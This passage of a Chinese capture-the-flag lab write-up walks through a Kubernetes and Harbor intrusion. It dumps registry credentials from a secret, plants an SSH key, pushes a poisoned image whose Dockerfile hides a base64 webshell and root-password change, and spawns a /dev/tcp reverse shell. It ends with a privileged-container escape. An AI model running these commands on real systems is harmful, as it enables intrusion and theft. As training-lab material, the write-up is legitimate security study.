kubectl -s https://172.22.15.75:6443/ --insecure-skip-tls-verify=true --token=eyJhbGci... describe nodes
```

![cloudnet_39](./images/39.webp)

这里列出集群所有资源类型，可以看到有secrets资源

```
kubectl --kubeconfig k8s.yaml api-resources
```

![cloudnet_40](./images/40.webp)

显示secrets资源，发现前面Dashboard中看到的`harbor-registry-secret`，打印出来

```
kubectl --kubeconfig k8s.yaml get secrets
kubectl --kubeconfig k8s.yaml get secrets harbor-registry-secret
kubectl --kubeconfig k8s.yaml get secret harbor-registry-secret -o jsonpath='{.data.\.dockerconfigjson}'
```

![cloudnet_41](./images/41.webp)

base64解码得到 harbor 的admin账密

```json
{"auths":{"172.22.18.64":{"username":"admin","password":"password@nk9DLwqce","auth":"YWRtaW46cGFzc3dvcmRAbms5REx3cWNl"}}}
```

#### Harbor私有仓库镜像拉取

登录之后就可以看到原本看不到的私有镜像仓库了

![cloudnet_42](./images/42.webp)

拉取`hospital/flag`镜像

![cloudnet_43](./images/43.webp)

拉之前要先用该账密登录一下docker

```
proxychains4 -q docker login 172.22.18.64
proxychains4 -q docker pull 172.22.18.64/hospital/flag@sha256:850b67d6a14da0e6ff76c87d9eb3dc6d788090ad5998e8d12244a6e235d3911a
或者
proxychains4 -q docker pull 172.22.18.64/hospital/flag:latest
```

pull的巨巨巨巨巨巨巨巨巨慢，进去拿到第七个flag

![cloudnet_44](./images/44.webp)

### flag8

#### Harbor镜像同步

接着看`hospital:system`镜像日志，可以看到admin每隔一段时间就会拉取该镜像

![cloudnet_45](./images/45.webp)

回到master节点那台宿主机，写个公钥

```
echo -e "\n\nssh-rsa AAAAB3N...kwaQ== root@kali\n\n" >> /simho/root/.ssh/authorized_keys

ssh root@172.22.15.75
```

![cloudnet_46](./images/46.webp)

可以看到内网ip`172.22.50.75`，还是通过scp传fscan扫一下新网段，在`172.22.50.45`机器有web服务

![cloudnet_47](./images/47.webp)

将`hospital/system`镜像pull到本地

```
proxychains4 -q docker pull 172.22.18.64/hospital/system:latest
```

发现该镜像也有web服务，对比发现该镜像跟`172.22.50.45`机器的web服务都有`p.php`文件，因此基本说明admin用户就是定时将镜像给pull到这台机器上

![cloudnet_48](./images/48.webp)

![cloudnet_49](./images/49.webp)

创建恶意Dockerfile文件，主要做了三个步骤

- 在web目录写webshell
- 给find文件添加suid权限
- 将root用户密码改为`password`

```
FROM 172.22.18.64/hospital/system

RUN echo ZWNobyAnPD9waHAgZXZhbCgkX1BPU1RbMV0pOz8+JyA+IC92YXIvd3d3L2h0bWwvc2hlbGwucGhwICYmIGNobW9kIHUrcyAvdXNyL2Jpbi9maW5k | base64 -d | bash && echo password | echo ZWNobyAicm9vdDpwYXNzd29yZCIgfCBjaHBhc3N3ZA== | base64 -d | bash

ENTRYPOINT ["/usr/sbin/apache2ctl", "-D", "FOREGROUND"]
```

在本地将该Dockerfile文件制作成镜像，并push到docker，等待20分钟一轮的拉取

```
proxychains4 -q docker build -t 172.22.18.64/hospital/system .
proxychains4 -q docker push 172.22.18.64/hospital/system
```

之后蚁剑连接，在tmp目录下新建一个sh脚本，内容是弹一个shell到master节点宿主机

shell.sh

```shell
#!/bin/sh
bash -c "/bin/bash -i >& /dev/tcp/172.22.15.75/4567 0>&1"
```

执行前记得先在master节点宿主机开启监听，应该那台机没有nc，因此先scp传一个上去

```
/usr/bin/find ./ -exec ./shell.sh \;
```

#### Docker privileged提权

此时提权到root权限，利用privileged提权逃逸，拿到该宿主机上的最后一个flag

```bash
cat /proc/self/status | grep -qi "0000003fffffffff" && echo "Is privileged mode" || echo "Not privileged mode"
cat /proc/self/status | grep CapEff
# 0000003fffffffff 或是 0000001fffffffff

df -h
mkdir /simho
mount /dev/vda3 /simho
cat /simho/flag.txt
```

![cloudnet_50](./images/50.webp)

### 拓扑图

根据整体环境，画了个大致的拓扑图

![cloudnet_51.png](./images/51.webp)

《受 益 良 多》.jpg
